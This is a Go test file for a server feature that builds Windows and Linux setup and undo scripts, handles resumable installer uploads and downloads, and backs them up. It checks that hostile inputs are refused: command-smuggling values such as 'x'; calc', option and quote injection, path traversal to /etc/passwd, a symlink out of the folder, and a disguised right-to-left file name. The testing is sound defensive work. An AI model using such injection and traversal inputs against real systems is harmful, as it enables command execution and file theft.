	if strings.Contains(out, "NOT-REACHED") || strings.Contains(out, "CALL winget [install] [--exact] [--id] [VideoLAN.VLC]") {
		t.Error("ran something it shouldn't")
	}
	run(filepath.Join(work, "do.ps1"), "y") // twice: the notes keep what was there first
	undone := run(filepath.Join(work, "undo.ps1"), "y")
	for _, w := range []string{
		"REG HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced HideFileExt = 1", "REG HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced Hidden = 7", // it was 7 before
		"REG removed HKCU:\\Software\\Policies\\Microsoft\\Windows\\Explorer DisableSearchBoxSuggestions", "CALL powercfg [/setactive] [381b4222-f694-41f0-9685-ff5bb260df2e]",
		"CALL powercfg [/change] [standby-timeout-ac] [45]", "CALL Set-TimeZone Pacific Standard Time", "CALL git [config] [--global] [--unset] [user.name]", "own-undone",
	} {
		if !strings.Contains(undone, w) {
			t.Errorf("undo is missing: %s\n%s", w, undone)
			break
		}
	}
	_ = filepath.WalkDir(home, func(p string, d os.DirEntry, _ error) error {
		if strings.HasSuffix(p, ".json") && strings.Contains(p, "S71Hub") {
			t.Errorf("a note is left: %s", p)
		}
		return nil
	})
	short := run(filepath.Join(work, "short.ps1"), "y")
	if !strings.Contains(short, "Failed: ") || !strings.Contains(short, "Broken.App") || !strings.Contains(short, "[--custom] [/X=") || !strings.Contains(short, "[--id] [Mozilla.Firefox]") {
		t.Errorf("short line:\n%s", short)
	}
}

func TestPCToolsScriptChecks(t *testing.T) {
	c := newPCClient(t)
	for name, body := range map[string]map[string]any{
		"no system":     {"apps": []string{"git"}},
		"no distro":     {"os": "linux", "apps": []string{"git"}},
		"nothing":       {"os": "windows"},
		"unknown value": {"os": "windows", "tweaks": []map[string]any{{"id": "win-power-plan", "values": map[string]string{"Scheme": "x'; calc"}}}},
		"unknown app":   {"os": "windows", "tweaks": []map[string]any{{"id": "win-remove-apps", "values": map[string]string{"Apps": "Microsoft.BingNews,*"}}}},
		"unknown zone":  {"os": "linux", "distro": "arch", "tweaks": []map[string]any{{"id": "lin-zone", "values": map[string]string{"zone": "Mars/Base"}}}},
		"option":        {"os": "linux", "distro": "arch", "tweaks": []map[string]any{{"id": "lin-git", "values": map[string]string{"author": "--unset"}}}},
		"quote":         {"os": "windows", "tweaks": []map[string]any{{"id": "win-git", "values": map[string]string{"Name": `a" b`}}}},
		"bad title":     {"os": "windows", "apps": []string{"git"}, "title": "a\ncalc"},
		"only Linux":    {"os": "windows", "apps": []string{"gparted"}},
	} {
		if w := c.do("POST", "/api/pctools/script", body); w.Code != 400 {
			t.Errorf("%s: %d %s", name, w.Code, w.Body)
		}
	}
	// what a distribution doesn't have is said, with where to get it
	s := c.ok("POST", "/api/pctools/script", map[string]any{"os": "linux", "distro": "debian", "apps": []string{"git", "veracrypt"}})
	if m := fmt.Sprint(s["missing"]); !strings.Contains(m, "VeraCrypt") || !strings.Contains(m, "https://veracrypt.io/") || !strings.Contains(s["text"].(string), "install it yourself: VeraCrypt") {
		t.Error(m)
	}
	// the list shown before it starts says what was picked, in words
	s = c.ok("POST", "/api/pctools/script", map[string]any{"os": "windows", "tweaks": []map[string]any{
		{"id": "win-remove-apps", "values": map[string]string{"Apps": "Microsoft.BingNews,Microsoft.SkypeApp"}}, {"id": "win-zone", "values": map[string]string{"Zone": "Europe/London"}},
		{"id": "win-git", "values": map[string]string{"Email": "alex@example.com"}}}})
	for _, want := range []string{"Apps to remove: News, Skype.", "Time zone: GMT Standard Time.", "E-mail: alex@example.com. First branch"} {
		if p := fmt.Sprint(s["plan"]); !strings.Contains(p, want) || strings.Contains(p, "Name: .") {
			t.Errorf("%q isn't in %s", want, p)
		}
	}
	// a set for undoing: only the settings
	s = c.ok("POST", "/api/pctools/script", map[string]any{"os": "windows", "undo": true, "apps": []string{"git"}, "tweaks": []map[string]any{{"id": "win-dark"}, {"id": "win-restore-point"}}})
	if x := s["text"].(string); strings.Contains(x, "winget") || !strings.Contains(x, "Undo-Reg") || strings.Contains(x, "Checkpoint") || s["file"] != "s71-setup-undo.ps1" || !strings.Contains(fmt.Sprint(s["notes"]), "restore point") {
		t.Error(x)
	}
}

// ---------- installer files ----------

func TestPCToolsFiles(t *testing.T) {
	c := newPCClient(t)
	tt := c.h.pctools
	c.unlockIt()
	data := bytes.Repeat([]byte("driver "), 100_000)
	sum := sha256.Sum256(data)
	start := func(name string, size int) string {
		t.Helper()
		return c.ok("POST", "/api/pctools/uploads", map[string]any{"name": name, "size": size, "group": "Drivers", "version": "1.2"})["id"].(string)
	}
	put := func(id string, off int, b []byte) *httptest.ResponseRecorder {
		return c.do("PUT", fmt.Sprintf("/api/pctools/uploads/%s?offset=%d", id, off), bytes.NewReader(b))
	}
	id := start(`C:\Users\me\GPU <driver>.exe`, len(data))
	half := len(data) / 2
	if w := put(id, 0, data[:half]); w.Code != 200 {
		t.Fatal(w.Body)
	}
	if w := put(id, 5, data[half:]); w.Code != 409 || !strings.Contains(w.Body.String(), fmt.Sprint(half)) {
		t.Errorf("at the wrong place: %d %s", w.Code, w.Body)
	}
	if w := put(id, half, append(slices.Clone(data[half:]), 'x')); w.Code != 400 {
		t.Errorf("more than it said: %d", w.Code)
	}
	// a restart of the hub: it carries on, after the code
	tt2 := newPCTools(c.h)
	c.h.pctools = tt2
	mux := http.NewServeMux()
	tt2.routes(mux)
	c.mux, tt = mux, tt2
	if g := c.ok("GET", "/api/pctools/uploads/"+id, nil); g["offset"] != float64(half) {
		t.Fatalf("after a restart: %v", g)
	}
	if w := put(id, half, data[half:]); w.Code != 403 || !strings.Contains(w.Body.String(), "needCode") {
		t.Errorf("carried on without the code: %d", w.Code)
	}
	c.unlockIt()
	var done map[string]any
	w := put(id, half, data[half:])
	_ = json.Unmarshal(w.Body.Bytes(), &done)
	if w.Code != 200 || done["name"] != "GPU _driver_.exe" {
		t.Fatalf("%d %v", w.Code, done)
	}
	list := func() map[string]map[string]any {
		out := map[string]map[string]any{}
		for _, f := range c.ok("GET", "/api/pctools", nil)["files"].(map[string]any)["list"].([]any) {
			m := f.(map[string]any)
			out[m["name"].(string)] = m
		}
		return out
	}
	name := "GPU _driver_.exe"
	if f := list()[name]; f == nil || f["sha256"] != nil || f["group"] != "Drivers" {
		t.Errorf("before the sum: %v", f)
	}
	tt.sumFiles(t.Context())
	if f := list()[name]; f["sha256"] != hex.EncodeToString(sum[:]) {
		t.Errorf("after: %v", f)
	}
	g := c.do("GET", "/api/pctools/files/"+strings.ReplaceAll(name, " ", "%20"), nil)
	if g.Code != 200 || !bytes.Equal(g.Body.Bytes(), data) || !strings.HasPrefix(g.Header().Get("Content-Disposition"), "attachment") || g.Header().Get("Content-Type") != "application/octet-stream" || !strings.Contains(g.Header().Get("Content-Security-Policy"), "sandbox") {
		t.Errorf("download: %d %v", g.Code, g.Header())
	}

	// the same name again doesn't replace the first
	id = start("tool.html", 3)
	put(id, 0, []byte("one"))
	id = start("../../tool.html", 3)
	if w := put(id, 0, []byte("two")); !strings.Contains(w.Body.String(), "tool (2).html") {
		t.Error(w.Body)
	}
	for _, bad := range []string{"", ".hidden", "..", "a\u202egpj.exe", strings.Repeat("x", 300)} {
		if w := c.do("POST", "/api/pctools/uploads", map[string]any{"name": bad, "size": 3}); w.Code != 400 {
			t.Errorf("%q: %d", bad, w.Code)
		}
	}
	if w := c.do("POST", "/api/pctools/uploads", map[string]any{"name": "huge", "size": int64(1) << 60}); w.Code != 507 {
		t.Errorf("too large for the disk: %d", w.Code)
	}

	// put there over the network, and a link that leads out of the folder
	if err := os.WriteFile(filepath.Join(tt.dir, "copied.iso"), []byte("abc"), 0o600); err != nil {
		t.Fatal(err)
	}
	old := time.Now().Add(-time.Hour)
	_ = os.Chtimes(filepath.Join(tt.dir, "copied.iso"), old, old)
	_ = os.Symlink("/etc/passwd", filepath.Join(tt.dir, "out"))
	_ = os.Mkdir(filepath.Join(tt.dir, "folder"), 0o700)
	tt.sumFiles(t.Context())
	l := list()
	if l["copied.iso"]["sha256"] != "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad" || l["out"] != nil || l["folder"] != nil {
		t.Errorf("%v", l)
	}
	for _, p := range []string{"out", "folder", "..%2Fpctools%2Fpctools.json", ".x", "%2Fetc%2Fpasswd"} {
		if w := c.do("GET", "/api/pctools/files/"+p, nil); w.Code != 404 {
			t.Errorf("%s: %d", p, w.Code)
		}
	}
	if w := c.do("DELETE", "/api/pctools/files/..%2Fpctools%2Fpctools.json", nil); w.Code != 404 {
		t.Errorf("deleting outside the folder: %d", w.Code)
	}

	// changed behind the page's back
	if err := os.WriteFile(filepath.Join(tt.dir, "copied.iso"), []byte("abd"), 0o600); err != nil {
		t.Fatal(err)
	}
	_ = os.Chtimes(filepath.Join(tt.dir, "copied.iso"), old, old.Add(time.Minute))
	tt.sumFiles(t.Context())
	if f := list()["copied.iso"]; f["was"] != "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad" {
		t.Errorf("a changed file isn't marked: %v", f)
	}
	c.ok("PUT", "/api/pctools/files/copied.iso", map[string]any{"notes": "seen", "version": "2"})
	if f := list()["copied.iso"]; f["was"] != "" || f["notes"] != "seen" {
		t.Errorf("%v", f)
	}
	c.ok("DELETE", "/api/pctools/files/copied.iso", nil)
	if list()["copied.iso"] != nil {
		t.Error("not deleted")
	}

	// an upload nobody finished
	id = start("left.bin", 10)
	put(id, 0, []byte("12345"))
	tt.expireUploads(time.Now().Add(time.Hour))
	if len(tt.ups) != 1 {
		t.Error("dropped too early")
	}
	tt.expireUploads(time.Now().Add(8 * 24 * time.Hour))
	if parts, _ := filepath.Glob(filepath.Join(tt.dir, ".*")); len(tt.ups) != 0 || len(parts) != 0 {
		t.Errorf("left: %v %v", tt.ups, parts)
	}
}

func TestPCToolsBackup(t *testing.T) {
	c := newPCClient(t)
	h := c.h
	h.syncServer = newSyncServer(h)
	h.backups = newBackups(h)
	c.unlockIt()
	c.ok("POST", "/api/pctools/apps", map[string]any{"name": "Kept", "winget": "A.B"})
	id := c.ok("POST", "/api/pctools/uploads", map[string]any{"name": "setup.exe", "size": 3})["id"].(string)
	if w := c.do("PUT", "/api/pctools/uploads/"+id+"?offset=0", strings.NewReader("abc")); w.Code != 200 {
		t.Fatal(w.Body)
	}
	h.pctools.sumFiles(t.Context())
	full := func() []string {
		var ids []string
		for _, p := range h.backups.parts() {
			if !p.Big || p.InFull {
				ids = append(ids, p.ID)
			}
		}
		return ids
	}
	if ids := full(); !slices.Contains(ids, "pctools") || slices.Contains(ids, "pctools-files") {
		t.Fatalf("full backup: %v", ids)
	}
	c.ok("PUT", "/api/pctools/files-in-backup", map[string]any{"on": true})
	if ids := full(); !slices.Contains(ids, "pctools-files") {
		t.Fatalf("full backup with files: %v", ids)
	}
	parts := slices.DeleteFunc(h.backups.parts(), func(p Part) bool { return !strings.HasPrefix(p.ID, "pctools") })
	name, err := h.backups.run(&Job{}, "part", parts)
	if err != nil {
		t.Fatal(err)
	}
	// lose the list and the file, add another file, and restore
	_ = os.Remove(filepath.Join(h.pctools.dir, "setup.exe"))
	_ = os.WriteFile(filepath.Join(h.pctools.dir, "newer.exe"), []byte("x"), 0o600)
	h.pctools.d.Apps = nil
	file := filepath.Join(h.cfg.BackupDir, name)
	m, err := readManifest(file, "")
	if err != nil {
		t.Fatal(err)
	}
	// a restore can bring back other scripts: an app may not, and a browser needs the code
	h.backups.routes(c.mux.(*http.ServeMux))
	clear(h.pctools.unlock)
	for _, part := range []string{"pctools", "pctools-files"} {
		if w := c.do("POST", "/api/restore", map[string]any{"name": name, "parts": []string{part}}); w.Code != 403 || !strings.Contains(w.Body.String(), `"needCode":true`) {
			t.Errorf("restoring %s without the code: %d %s", part, w.Code, w.Body)
		}
	}
	c.unlockIt()
	app := *c
	app.cookie = ""
	app.bearer, _ = h.auth.NewAppSession(httptest.NewRequest("GET", "/", nil), "Phone", "android")
	if w := app.do("POST", "/api/restore", map[string]any{"name": name}); w.Code != 403 || h.backups.job != nil {
		t.Errorf("an app restored it: %d %s", w.Code, w.Body)
	}
	if err := h.backups.restore(&Job{}, file, "", m, []string{"pctools", "pctools-files"}, false); err != nil {
		t.Fatal(err)
	}
	if len(h.pctools.d.Apps) != 1 || h.pctools.d.Files["setup.exe"] == nil {
		t.Errorf("the list wasn't restored: %+v", h.pctools.d)
	}
	for n, want := range map[string]string{"setup.exe": "abc", "newer.exe": "x"} {
		if b, _ := os.ReadFile(filepath.Join(h.pctools.dir, n)); string(b) != want {
			t.Errorf("%s: %q", n, b)
		}
	}
	aside, _ := filepath.Glob(filepath.Join(h.cfg.ConfigDir, ".before-restore-*")) // named by the second
	for _, d := range aside {
		_ = os.RemoveAll(d)
	}
	if w := c.do("POST", "/api/restore", map[string]any{"name": name, "parts": []string{"pctools"}}); w.Code != 200 {
		t.Fatalf("restoring with the code: %d %s", w.Code, w.Body)
	}
	for i := 0; ; i++ {
		h.backups.mu.Lock()
		j := *h.backups.job
		h.backups.mu.Unlock()
		if !j.Finished.IsZero() {
			if j.Error != "" {
				t.Error(j.Error)
			}
			break
		}
		if i > 500 {
			t.Fatal("the restore didn't finish")
		}
		time.Sleep(10 * time.Millisecond)
	}
}
